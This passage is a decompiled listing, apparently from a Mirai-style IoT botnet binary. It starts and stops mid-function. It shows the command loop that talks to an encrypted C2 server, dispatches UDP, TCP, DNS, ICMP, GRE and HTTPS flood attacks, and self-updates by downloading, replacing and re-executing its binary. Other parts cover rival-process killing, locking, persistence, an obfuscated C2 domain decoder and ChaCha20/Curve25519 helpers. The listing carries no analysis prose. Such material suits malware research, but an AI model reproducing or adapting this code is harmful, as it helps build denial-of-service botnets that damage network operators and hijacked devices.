              if (*(int *)(PTR_PTR_0008ff24 + 0xa50) == 0) {
                *(undefined4 *)(PTR_PTR_0008ff24 + 0xa50) = 1;
                iVar5 = (*(code *)puVar3)();
                if ((iVar5 < 1) && (iVar5 != -1)) {
                  if (-1 < *(int *)(puVar4 + -0x420)) {
                    (*(code *)PTR_close_0008fecc)();
                    *(undefined4 *)(puVar4 + -0x420) = 0xffffffff;
                  }
                  rival_killer_init();
                  killer_init();
                  locker_init();
                  (*(code *)PTR_persist_init_0008ff34)();
                  decoys_burn();
                  goto LAB_00019614;
                }
              }
              uVar12 = rand_next();
              local_60 = (undefined1 *)((uVar12 & 0xf) + 10);
              local_3c = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b50;
              local_4c = 0;
LAB_0001975c:
              do {
                uVar21 = (*(code *)PTR___time64_0008ff40)(0);
                puVar10 = (undefined1 *)uVar21 + -local_4c._4_4_;
                iVar5 = ((int)((ulonglong)uVar21 >> 0x20) - local_4c._0_4_) -
                        (uint)((undefined1 *)uVar21 < puVar10);
                if ((-1 < iVar5) && (((int)local_60 >> 0x1f != iVar5 || (local_60 <= puVar10)))) {
                  local_1ad8 = (undefined *)0x50494e47;
                  local_1ad4[0] = 0;
                  iVar5 = crypto_send_packet(ppuVar9,&local_1ad8,4);
                  if (iVar5 < 0) goto LAB_00019570;
                  uVar12 = rand_next();
                  local_60 = (undefined1 *)((uVar12 & 0xf) + 10);
                  local_4c = uVar21;
                }
                local_88 = 0;
                local_84 = 1;
                local_80 = 0;
                local_7c = 0;
                (*(code *)PTR_setsockopt_0008ff44)(ppuVar9,0xffff,0x42,&local_88,0x10);
                iVar5 = crypto_recv_packet(ppuVar9,auStack_4bc,0xff,local_50);
                puVar3 = local_3c;
              } while ((iVar5 != 0) || (local_64 == 0));
              auStack_4bc[local_64] = 0;
              iVar5 = (*(code *)PTR_strncmp_0008ff48)(auStack_4bc,puVar3,7);
              ppuVar13 = &local_1ad8;
              if (iVar5 != 0) {
                iVar5 = (*(code *)PTR_strncmp_0008ff48)
                                  (auStack_4bc,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2aa0,5);
                if (iVar5 == 0) {
                  iVar5 = (*(code *)PTR_atoi_0008ff8c)(auStack_4b7);
                  piVar17 = (int *)(PTR_PTR_0008ff24 + 0xa54);
                  piVar19 = (int *)(PTR_PTR_0008ff24 + 0xc54);
                  do {
                    if ((0 < piVar17[1]) && ((iVar5 == 0 || (*piVar17 == iVar5)))) {
                      (*(code *)PTR_kill_0008ff50)(piVar17[1],9);
                      *piVar17 = 0;
                      piVar17[1] = 0;
                    }
                    piVar17 = piVar17 + 2;
                  } while (piVar17 != piVar19);
                }
                else {
                  iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                    (auStack_4bc,
                                     PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a98);
                  if (iVar5 == 0) {
                    puVar15 = (undefined4 *)(PTR_PTR_0008ff24 + 0xa54);
                    puVar20 = (undefined4 *)(PTR_PTR_0008ff24 + 0xc54);
                    do {
                      if (0 < (int)puVar15[1]) {
                        (*(code *)PTR_kill_0008ff50)(puVar15[1],9);
                        *puVar15 = 0;
                        puVar15[1] = 0;
                      }
                      puVar15 = puVar15 + 2;
                    } while (puVar20 != puVar15);
                    local_1bc = 0;
                    (*(code *)PTR_memset_0008fea8)(auStack_1b8,0,0x7c);
                    (*local_54)(&local_1bc);
                    local_40 = &local_bc;
                    local_bc = 0;
                    local_b8 = 0;
                    local_b4 = 0;
                    local_b0 = 0;
                    local_ac = 0;
                    local_a8 = 0;
                    local_a4 = 0;
                    local_a0 = 0;
                    util_get_binary_arch(local_40,0x20);
                    local_6bc = 0;
                    (*(code *)PTR_memset_0008fea8)(auStack_6b8,0,0x1fc);
                    local_34 = (undefined4 *)PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
                    iVar5 = (*(code *)PTR_readlink_0008ff90)
                                      (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,
                                       &local_6bc,0x1ff);
                    puVar15 = local_40;
                    if (0 < iVar5) {
                      auStack_6b8[iVar5 + -4] = 0;
                    }
                    local_40 = (undefined4 *)util_get_binary_name_by_arch(puVar15);
                    iVar5 = (*(code *)PTR_strstr_0008ff98)
                                      (&local_6bc,
                                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a80);
                    puVar15 = local_40;
                    if (iVar5 != 0) {
                      puVar15 = auStack_13c;
                      (*(code *)PTR_snprintf_0008feec)
                                (puVar15,0x40,
                                 PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a74,local_40);
                    }
                    local_40 = puVar15;
                    iVar5 = util_download_bin_with_tools(puVar15,puVar2 + -0x2a68);
                    if (iVar5 < 1) {
                      iVar5 = util_ftp_download_file(&local_1bc,0xe34,local_40,puVar2 + -0x2a68);
                      if (iVar5 < 1) goto LAB_0001975c;
                    }
                    iVar5 = util_verify_elf_magic(local_44);
                    if (iVar5 != 0) {
                      (*(code *)PTR_close_0008fecc)(ppuVar9);
                      killer_kill();
                      locker_kill();
                      local_8bc = 0;
                      (*(code *)PTR_memset_0008fea8)(auStack_8b8,0,0x1fc);
                      iVar5 = (*(code *)PTR_readlink_0008ff90)
                                        (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a90,
                                         &local_8bc,0x1ff);
                      if (iVar5 < 1) break;
                      auStack_8b8[iVar5 + -4] = 0;
                      puVar10 = (undefined1 *)(*(code *)PTR_open_0008fec4)(&local_8bc,0);
                      if (puVar10 != (undefined1 *)0xffffffff) {
                        local_1ad8 = (undefined *)0x0;
                        local_60 = puVar10;
                        iVar5 = (*(code *)PTR_ioctl_0008ffac)(puVar10,0x40046601,ppuVar13);
                        if (iVar5 == 0) {
                          local_1ad8 = (undefined *)((uint)local_1ad8 & 0xffffffcf);
                          (*(code *)PTR_ioctl_0008ffac)(local_60,0x80046602,ppuVar13);
                        }
                        (*(code *)PTR_close_0008fecc)(local_60);
                      }
                      (*(code *)PTR_snprintf_0008feec)
                                (&local_ad8,0x21c,
                                 PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a54,&local_8bc)
                      ;
                      (*(code *)PTR_rename_0008ffb0)(&local_8bc,&local_ad8);
                      local_60 = (undefined1 *)(*(code *)PTR_open_0008fec4)(puVar2 + -0x2a68,0);
                      puVar10 = (undefined1 *)(*(code *)PTR_open_0008fec4)(&local_8bc,0x301,0x1ed);
                      if ((int)local_60 < 0) {
                        puVar14 = puVar10;
                        if (-1 < (int)puVar10) goto LAB_0001a284;
                      }
                      else {
                        puVar14 = local_60;
                        if (-1 < (int)puVar10) goto LAB_0001a15c;
LAB_0001a284:
                        (*(code *)PTR_close_0008fecc)(puVar14);
                      }
                      (*(code *)PTR_rename_0008ffb0)(&local_ad8,&local_8bc);
                      (*(code *)PTR_unlink_0008ffb8)(puVar2 + -0x2a68);
                      break;
                    }
                    (*(code *)PTR_unlink_0008ffb8)(local_44);
                  }
                }
                goto LAB_0001975c;
              }
              local_ad8 = 0;
              local_ad4 = 0;
              local_ad0 = 0;
              local_acc = 0;
              local_ac8 = 0;
              local_ac4 = 0;
              local_ac0 = 0;
              local_abc = 0;
              local_1ad8 = (undefined *)0x0;
              (*(code *)PTR_memset_0008fea8)(local_58,0,0xfc);
              local_1bc = 0;
              local_6bc = 0;
              local_8bc = 0;
              iVar5 = (*(code *)PTR_sscanf_0008ff4c)
                                (auStack_4b5,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b48
                                 ,&local_ad8,&local_1ad8,&local_1bc,&local_6bc,&local_8bc);
              if (iVar5 < 4) goto LAB_0001975c;
              puVar15 = (undefined4 *)(PTR_PTR_0008ff24 + 0xa54);
              puVar16 = (undefined4 *)(PTR_PTR_0008ff24 + 0xc54);
              bVar1 = false;
              puVar20 = puVar15;
              local_40 = puVar15;
              do {
                if (0 < (int)puVar20[1]) {
                  local_34 = puVar20;
                  local_30 = puVar15;
                  local_2c = puVar16;
                  iVar5 = (*(code *)PTR_kill_0008ff50)(puVar20[1],0);
                  puVar15 = local_30;
                  puVar20 = local_34;
                  puVar16 = local_2c;
                  if (iVar5 == 0) {
                    bVar1 = true;
                  }
                  else {
                    local_34[1] = 0;
                    *local_34 = 0;
                  }
                }
                puVar20 = puVar20 + 2;
              } while (puVar20 != puVar16);
              if (bVar1) goto LAB_0001975c;
              local_34 = puVar15;
              iVar5 = (*(code *)PTR_fork_0008feb4)();
              if (iVar5 != 0) {
                if ((0 < iVar5) && (puVar15 = local_34, iVar7 = 0, 0 < local_8bc)) {
                  do {
                    iVar8 = iVar7 + 1;
                    if (puVar15[1] == 0) {
                      local_40[iVar7 * 2] = local_8bc;
                      (local_40 + iVar7 * 2)[1] = iVar5;
                      break;
                    }
                    puVar15 = puVar15 + 2;
                    iVar7 = iVar8;
                  } while (iVar8 != 0x40);
                }
                goto LAB_0001975c;
              }
              if (-1 < *(int *)(puVar4 + -0x420)) {
                (*(code *)PTR_close_0008fecc)();
                *(undefined4 *)(puVar4 + -0x420) = 0xffffffff;
              }
              ppuVar9 = (undefined **)resolve_target(ppuVar13);
              iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                (&local_ad8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b2c)
              ;
              if (iVar5 != 0) {
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b20);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_udpplain_0008ff5c;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b14);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_udpbypass_0008ff60;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b08);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_dns_0008ff64;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b04);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_icmp_0008ff68;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2afc);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_greip_0008ff6c;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2af4);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_tcpflood_0008ff70;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2ae8);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_tcpstorm_0008ff74;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2adc);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  ppuVar13 = ppuVar9;
                  pcVar18 = (code *)PTR_attack_tcpbypass_0008ff78;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2ad0);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  pcVar18 = (code *)PTR_attack_httpskill_0008ff7c;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2ac4);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  pcVar18 = (code *)PTR_attack_httpspost_0008ff80;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2ab8);
                if (iVar5 == 0) {
                  uVar12 = local_1bc & 0xffff;
                  pcVar18 = (code *)PTR_attack_httpsbypass_0008ff84;
                  goto LAB_00019a50;
                }
                iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_ad8,
                                   PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2aac);
                if (iVar5 != 0) goto code_r0x00019cc8;
                goto LAB_00019ce8;
              }
              uVar12 = local_1bc & 0xffff;
              ppuVar13 = ppuVar9;
              pcVar18 = (code *)PTR_attack_udpflood_0008ff58;
LAB_00019a50:
              (*pcVar18)(ppuVar13,uVar12,local_6bc);
            } while( true );
          }
        }
        goto LAB_00019570;
      }
    }
    uVar6 = 0;
  }
  return uVar6;
LAB_0001a15c:
  while( true ) {
    iVar5 = (*(code *)PTR_read_0008ffb4)(local_60,ppuVar13,0x1000);
    if (iVar5 < 1) break;
    (*(code *)PTR_write_0008ffc4)(puVar10,ppuVar13,iVar5);
  }
  (*(code *)PTR_close_0008fecc)(local_60);
  (*(code *)PTR_close_0008fecc)(puVar10);
  (*(code *)PTR_unlink_0008ffb8)(puVar2 + -0x2a68);
  (*(code *)PTR_unlink_0008ffb8)(&local_ad8);
  local_68 = 0;
  local_6c = &local_8bc;
  if (-1 < *(int *)(PTR_PTR_0008ff24 + -0x420)) {
    (*(code *)PTR_close_0008fecc)();
  }
  (*(code *)PTR_execv_0008ffbc)(&local_8bc,&local_6c);
LAB_00019570:
  (*(code *)PTR_close_0008fecc)(ppuVar9);
  (*(code *)PTR_sleep_0008ff14)(5);
  goto LAB_00019430;
code_r0x00019cc8:
  iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                    (&local_ad8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2aa8);
  if (iVar5 == 0) {
LAB_00019ce8:
    util_run_external_method(&local_ad8,ppuVar13,local_1bc & 0xffff,local_6bc);
  }
  goto LAB_00019614;
}

// ---- _start @ 0001a300 ----
void processEntry _start(void)

{
  FUN_0001a314();
  halt_baddata();
}

// ---- FUN_0001a314 @ 0001a314 ----
void FUN_0001a314(void)

{
  uint *puVar1;
  uint *puVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint *puVar7;
  int *piVar8;
  int *unaff_retaddr;
  code *pcVar9;
  undefined1 auStackX_0 [16];
  uint auStack_118 [32];
  uint auStack_98 [3];
  int *piStack_8c;
  int iStack_88;
  int iStack_84;
  int iStack_7c;
  uint uStack_18;
  code *pcStack_14;
  
  puVar7 = (uint *)((int)unaff_retaddr + (unaff_retaddr[2] - *unaff_retaddr));
  pcVar9 = _start_c;
  piVar8 = (int *)register0x00000074;
  (*(code *)((int)unaff_retaddr + (unaff_retaddr[1] - *unaff_retaddr)))();
  iVar6 = *piVar8 + 2;
  do {
    iVar3 = iVar6;
    iVar6 = iVar3 + 1;
  } while (piVar8[iVar3] != 0);
  puVar1 = (uint *)(piVar8 + iVar3 + 1);
  puVar2 = auStack_98;
  do {
    *puVar2 = 0;
    puVar2 = puVar2 + 1;
    pcStack_14 = pcVar9;
  } while (puVar2 != &uStack_18);
  while( true ) {
    uVar4 = *puVar1;
    if (uVar4 == 0) break;
    if (uVar4 < 0x20) {
      auStack_98[uVar4] = puVar1[1];
    }
    puVar1 = puVar1 + 2;
  }
  puVar2 = auStack_118;
  do {
    *puVar2 = 0;
    puVar2 = puVar2 + 1;
    puVar1 = puVar7;
  } while (puVar2 != auStack_98);
  while( true ) {
    uVar4 = *puVar1;
    if (uVar4 == 0) break;
    if (uVar4 < 0x20) {
      auStack_118[uVar4] = puVar1[1];
    }
    puVar1 = puVar1 + 2;
  }
  iVar6 = iStack_84;
  if (iStack_7c == 0) {
    while (iStack_7c = iVar6, iStack_7c != 0) {
      if (*piStack_8c == 2) {
        iStack_7c = (int)puVar7 - piStack_8c[2];
        break;
      }
      piStack_8c = (int *)((int)piStack_8c + iStack_88);
      iVar6 = iStack_7c + -1;
    }
  }
  uVar4 = 0;
  for (; uVar5 = *puVar7, uVar5 != 0; puVar7 = puVar7 + 2) {
    if (uVar5 == 0x7000000a) {
      uVar4 = puVar7[1];
    }
  }
  for (; uVar5 != uVar4; uVar5 = uVar5 + 1) {
    piVar8 = (int *)(uVar5 * 4 + iStack_7c + auStack_118[3]);
    *piVar8 = *piVar8 + iStack_7c;
  }
  iVar6 = iStack_7c + auStack_118[0x11] + auStack_118[0x12];
  for (; piVar8 = (int *)(iVar6 - auStack_118[0x12]), auStack_118[0x12] != 0;
      auStack_118[0x12] = auStack_118[0x12] + -8) {
    uVar4 = piVar8[1];
    if (((uVar4 & 0xff) == 3) && (uVar4 >> 8 == 0)) {
      piVar8 = (int *)(iStack_7c + *piVar8);
      *piVar8 = *piVar8 + iStack_7c;
    }
  }
  iVar6 = iStack_7c + auStack_118[7] + auStack_118[8];
  for (; piVar8 = (int *)(iVar6 - auStack_118[8]), auStack_118[8] != 0;
      auStack_118[8] = auStack_118[8] + -0xc) {
    if (((piVar8[1] & 0xffU) == 3) && ((uint)piVar8[1] >> 8 == 0)) {
      *(int *)(*piVar8 + iStack_7c) = piVar8[2] + iStack_7c;
    }
  }
  FUN_0001a488();
  halt_baddata();
}

// ---- _start_c @ 0001a340 ----
void _start_c(int *param_1,uint *param_2)

{
  uint *puVar1;
  uint *puVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  int *piVar7;
  uint local_108 [32];
  uint local_88 [3];
  int *local_7c;
  int local_78;
  int local_74;
  int local_6c;
  uint uStack_8;
  
  iVar6 = *param_1 + 2;
  do {
    iVar3 = iVar6;
    iVar6 = iVar3 + 1;
  } while (param_1[iVar3] != 0);
  puVar1 = (uint *)(param_1 + iVar3 + 1);
  puVar2 = local_88;
  do {
    *puVar2 = 0;
    puVar2 = puVar2 + 1;
  } while (puVar2 != &uStack_8);
  while( true ) {
    uVar4 = *puVar1;
    if (uVar4 == 0) break;
    if (uVar4 < 0x20) {
      local_88[uVar4] = puVar1[1];
    }
    puVar1 = puVar1 + 2;
  }
  puVar2 = local_108;
  do {
    *puVar2 = 0;
    puVar2 = puVar2 + 1;
    puVar1 = param_2;
  } while (puVar2 != local_88);
  while( true ) {
    uVar4 = *puVar1;
    if (uVar4 == 0) break;
    if (uVar4 < 0x20) {
      local_108[uVar4] = puVar1[1];
    }
    puVar1 = puVar1 + 2;
  }
  iVar6 = local_74;
  if (local_6c == 0) {
    while (local_6c = iVar6, local_6c != 0) {
      if (*local_7c == 2) {
        local_6c = (int)param_2 - local_7c[2];
        break;
      }
      local_7c = (int *)((int)local_7c + local_78);
      iVar6 = local_6c + -1;
    }
  }
  uVar4 = 0;
  for (; uVar5 = *param_2, uVar5 != 0; param_2 = param_2 + 2) {
    if (uVar5 == 0x7000000a) {
      uVar4 = param_2[1];
    }
  }
  for (; uVar5 != uVar4; uVar5 = uVar5 + 1) {
    piVar7 = (int *)(uVar5 * 4 + local_6c + local_108[3]);
    *piVar7 = *piVar7 + local_6c;
  }
  iVar6 = local_6c + local_108[0x11] + local_108[0x12];
  for (; piVar7 = (int *)(iVar6 - local_108[0x12]), local_108[0x12] != 0;
      local_108[0x12] = local_108[0x12] + -8) {
    uVar4 = piVar7[1];
    if (((uVar4 & 0xff) == 3) && (uVar4 >> 8 == 0)) {
      piVar7 = (int *)(local_6c + *piVar7);
      *piVar7 = *piVar7 + local_6c;
    }
  }
  iVar6 = local_6c + local_108[7] + local_108[8];
  for (; piVar7 = (int *)(iVar6 - local_108[8]), local_108[8] != 0;
      local_108[8] = local_108[8] + -0xc) {
    if (((piVar7[1] & 0xffU) == 3) && ((uint)piVar7[1] >> 8 == 0)) {
      *(int *)(*piVar7 + local_6c) = piVar7[2] + local_6c;
    }
  }
  FUN_0001a488();
  halt_baddata();
}

// ---- FUN_0001a488 @ 0001a488 ----

void FUN_0001a488(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int *unaff_retaddr;
  (*(code *)((int)unaff_retaddr + (unaff_retaddr[1] - *unaff_retaddr)))(param_1,param_3);
  return;
}

// ---- __dls2 @ 0001a594 ----

void __dls2(undefined4 param_1,undefined4 *param_2)

{
  (*(code *)PTR___libc_start_main_0008fe6c)
            (PTR_main_0008fe74,*param_2,param_2 + 1,PTR__init_0008fe70,PTR__fini_0008fe68,0);
  return;
}

// ---- deregister_tm_clones @ 0001a5f0 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 0001a630 ----
void register_tm_clones(void)

{
  return;
}

// ---- __do_global_dtors_aux @ 0001a684 ----
void __do_global_dtors_aux(void)

{
  undefined *puVar1;
  
  puVar1 = PTR_PTR_0008ff24;
  if (PTR_PTR_0008ff24[0xa30] == '\0') {
    deregister_tm_clones();
    puVar1[0xa30] = 1;
  }
  return;
}

// ---- frame_dummy @ 0001a734 ----
void frame_dummy(void)

{
  register_tm_clones();
  return;
}

// ---- get_cnc_domain @ 0001a790 ----

void get_cnc_domain(int param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  undefined *puVar6;
  byte *pbVar7;
  
  uVar5 = 0;
  uVar3 = 0xe06c;
  uVar4 = 0x3d295e83;
  puVar6 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a4c;
  do {
    pbVar7 = (byte *)(param_1 + uVar5);
    uVar4 = uVar4 * 0x41c64e6d + 0x3039;
    uVar3 = uVar3 * 0x41c64e6d + 0x3039;
    uVar1 = (uVar4 >> 0x10 ^ uVar3 >> 8 ^ (uint)(byte)puVar6[4]) & 0xff ^
            (uVar5 & 0xff) * ((uVar5 & 0xff) + 0x1d) + 0x3b;
    uVar2 = uVar5 + 2 & 7;
    uVar5 = uVar5 + 1;
    *pbVar7 = ~((byte)(uVar1 << uVar2) | (byte)((uVar1 & 0xff) >> (-uVar2 & 7)));
    puVar6 = puVar6 + 1;
  } while (uVar5 != 0xf);
  *(undefined1 *)(param_1 + 0xf) = 0;
  return;
}

// ---- crash_handler @ 0001a84c ----

void crash_handler(undefined4 param_1)

{
  (*(code *)PTR_signal_0008fe94)(param_1,0);
  (*(code *)PTR_raise_0008fe98)(param_1);
  return;
}

// ---- get_master_key @ 0001a898 ----

void get_master_key(int param_1)

{
  int iVar1;
  int iVar2;
  undefined *puVar3;
  int iVar4;
  byte *pbVar5;
  
  puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
  iVar4 = 0;
  do {
    iVar1 = iVar4 + -0x29a8;
    iVar2 = iVar4 + -0x2988;
    pbVar5 = (byte *)(param_1 + iVar4);
    iVar4 = iVar4 + 1;
    *pbVar5 = puVar3[iVar1] ^ puVar3[iVar2];
  } while (iVar4 != 0x20);
  return;
}

// ---- wipe_memory @ 0001a8e8 ----

void wipe_memory(undefined1 *param_1,int param_2)

{
  undefined1 *puVar1;
  
  puVar1 = param_1 + param_2;
  for (; param_1 != puVar1; param_1 = param_1 + 1) {
    *param_1 = 0;
  }
  return;
}

// ---- chacha20_quarter_round @ 0001a908 ----

void chacha20_quarter_round(uint *param_1,uint *param_2,uint *param_3,uint *param_4)

{
  uint uVar1;
  uint uVar2;
  
  uVar2 = *param_2;
  uVar1 = *param_1;
  *param_1 = uVar1 + uVar2;
  uVar1 = uVar1 + uVar2 ^ *param_4;
  uVar1 = uVar1 >> 0x10 | uVar1 << 0x10;
  *param_4 = uVar1;
  uVar1 = uVar1 + *param_3;
  *param_3 = uVar1;
  uVar1 = uVar1 ^ *param_2;
  uVar1 = uVar1 >> 0x14 | uVar1 << 0xc;
  *param_2 = uVar1;
  uVar1 = uVar1 + *param_1;
  *param_1 = uVar1;
  uVar1 = uVar1 ^ *param_4;
  uVar1 = uVar1 >> 0x18 | uVar1 << 8;
  *param_4 = uVar1;
  uVar1 = uVar1 + *param_3;
  *param_3 = uVar1;
  uVar1 = uVar1 ^ *param_2;
  *param_2 = uVar1 << 7 | uVar1 >> 0x19;
  return;
}

// ---- car25519 @ 0001a9c0 ----

void car25519(int *param_1)

{
  longlong lVar1;
  int *piVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  int *piVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  uint uVar12;
  
  piVar2 = param_1;
  iVar9 = 0;
  do {
    uVar3 = piVar2[1] + 0x10000;
    iVar4 = (uint)(uVar3 < (uint)piVar2[1]) + *piVar2;
    *piVar2 = iVar4;
    piVar2[1] = uVar3;
    iVar10 = iVar9 + 1;
    iVar5 = 0;
    if (iVar9 < 0xf) {
      iVar5 = iVar10;
    }
    uVar8 = iVar4 * 0x10000 | uVar3 >> 0x10;
    uVar7 = uVar8 - 1;
    iVar11 = (iVar4 >> 0x10) - (uint)(uVar8 == 0);
    piVar6 = param_1 + iVar5 * 2;
    lVar1 = (ulonglong)(uint)(iVar9 == 0xf) * (ulonglong)uVar7 * 0x25;
    uVar12 = (uint)lVar1;
    uVar7 = uVar12 + uVar7;
    uVar8 = piVar6[1] + uVar7;
    *piVar6 = (uint)(uVar8 < (uint)piVar6[1]) +
              *piVar6 + (uint)(uVar7 < uVar12) +
                        iVar11 * (uint)(iVar9 == 0xf) * 0x25 + (int)((ulonglong)lVar1 >> 0x20) +
                        iVar11;
    piVar6[1] = uVar8;
    uVar3 = piVar2[1] - (uVar3 & 0xffff0000);
    *piVar2 = (*piVar2 - iVar4) - (uint)((uint)piVar2[1] < uVar3);
    piVar2[1] = uVar3;
    piVar2 = piVar2 + 2;
    iVar9 = iVar10;
  } while (iVar10 != 0x10);
  return;
}

// ---- sel25519 @ 0001aaf8 ----

void sel25519(uint *param_1,uint *param_2,int param_3)

{
  uint uVar1;
  uint uVar2;
  uint *puVar3;
  uint *puVar4;
  
  puVar3 = param_2;
  do {
    uVar2 = (*puVar3 ^ *param_1) & -param_3 >> 0x1f;
    uVar1 = (puVar3[1] ^ param_1[1]) & -param_3;
    *param_1 = *param_1 ^ uVar2;
    param_1[1] = param_1[1] ^ uVar1;
    puVar4 = puVar3 + 2;
    *puVar3 = *puVar3 ^ uVar2;
    puVar3[1] = puVar3[1] ^ uVar1;
    param_1 = param_1 + 2;
    puVar3 = puVar4;
  } while (puVar4 != param_2 + 0x20);
  return;
}

// ---- A @ 0001ab60 ----

void A(int param_1,int param_2,int param_3)

{
  int iVar1;
  int *piVar2;
  uint uVar3;
  int *piVar4;
  uint uVar5;
  int *piVar6;
  
  iVar1 = 0;
  do {
    piVar2 = (int *)(param_2 + iVar1);
    piVar4 = (int *)(param_3 + iVar1);
    uVar3 = piVar2[1];
    uVar5 = uVar3 + piVar4[1];
    piVar6 = (int *)(param_1 + iVar1);
    iVar1 = iVar1 + 8;
    *piVar6 = (uint)(uVar5 < uVar3) + *piVar2 + *piVar4;
    piVar6[1] = uVar5;
  } while (iVar1 != 0x80);
  return;
}

// ---- Z @ 0001abac ----

void Z(int param_1,int param_2,int param_3)

{
  int iVar1;
  int *piVar2;
  uint uVar3;
  int *piVar4;
  uint uVar5;
  int *piVar6;
  
  iVar1 = 0;
  do {
    piVar4 = (int *)(param_2 + iVar1);
    piVar2 = (int *)(param_3 + iVar1);
    uVar5 = piVar4[1];
    uVar3 = uVar5 - piVar2[1];
    piVar6 = (int *)(param_1 + iVar1);
    iVar1 = iVar1 + 8;
    *piVar6 = (*piVar4 - *piVar2) - (uint)(uVar5 < uVar3);
    piVar6[1] = uVar3;
  } while (iVar1 != 0x80);
  return;
}

// ---- M @ 0001abf8 ----

void M(undefined4 param_1,int param_2,int *param_3)

{
  uint *puVar1;
  longlong lVar2;
  int *piVar3;
  int *piVar4;
  int *piVar5;
  int iVar6;
  int *piVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  undefined1 auStack_108 [248];
  
  piVar3 = (int *)(*(code *)PTR_memset_0008fea8)(auStack_108,0,0xf8);
  iVar6 = 0;
  piVar4 = piVar3;
  do {
    piVar5 = (int *)(param_2 + iVar6 * 8);
    iVar11 = *piVar5;
    uVar10 = piVar5[1];
    piVar5 = piVar4;
    piVar7 = param_3;
    do {
      puVar1 = (uint *)(piVar7 + 1);
      iVar8 = *piVar7;
      piVar7 = piVar7 + 2;
      lVar2 = (ulonglong)*puVar1 * (ulonglong)uVar10;
      uVar9 = piVar5[1] + (int)lVar2;
      *piVar5 = (uint)(uVar9 < (uint)piVar5[1]) +
                *piVar5 + *puVar1 * iVar11 + iVar8 * uVar10 + (int)((ulonglong)lVar2 >> 0x20);
      piVar5[1] = uVar9;
      piVar5 = piVar5 + 2;
